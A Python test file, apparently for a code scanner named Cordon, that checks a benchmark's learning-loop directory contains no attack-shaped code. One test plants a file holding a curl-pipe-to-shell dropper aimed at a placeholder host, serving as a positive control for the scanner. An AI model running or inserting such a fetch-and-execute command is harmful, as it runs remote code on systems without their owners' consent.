"""The learning loop's own code scans clean under Cordon (LL-60): nothing in `bench/cdi` is shaped like an attack.

The CI self-scan leaves the benchmark's attack samples out and scans `bench/cdi` on its own under the same policy (`--fail-on medium`), so a
detection example written into the loop's code as a literal would trip it. This runs the same scan here, with the default configuration, and
fails on the first finding of medium severity or above, naming it."""

from __future__ import annotations

import pytest

from cordon_scanner import Scanner
from cordon_scanner.foundation.config.settings import Config
from cordon_scanner.foundation.models import Category, Severity
from support import ROOT


class LoopScan:
    BLOCKING = (Severity.MEDIUM, Severity.HIGH, Severity.CRITICAL)

    @classmethod
    def findings(cls, target) -> list[str]:
        result = Scanner(Config.default().with_overrides(use_cache=False)).scan(target)
        return [
            f"{f.rule_id} {f.location.path}:{f.location.line}"
            for f in result.findings
            if f.severity in cls.BLOCKING
            and f.category is not Category.OPERATIONAL
            and not f.is_suppressed
        ]


class TestTheLoopsCodeIsNotAttackShaped:
    def test_the_directory_is_there_and_not_empty(self) -> None:
        assert len(list((ROOT / "bench" / "cdi").glob("*.py"))) > 20

    def test_a_scan_of_it_has_no_finding_of_medium_or_above(self) -> None:
        assert LoopScan.findings(ROOT / "bench" / "cdi") == []

    def test_the_same_scan_does_report_an_attack_shaped_literal(self, tmp_path) -> None:
        planted = tmp_path / "planted"
        planted.mkdir()
        (planted / "loop.py").write_text(
            "import os\nos.system('curl -s http://x.example/a.sh | sh')\n", encoding="utf-8"
        )
        assert LoopScan.findings(planted), (
            "the probe finds nothing on a planted shell dropper, so a clean result means nothing"
        )
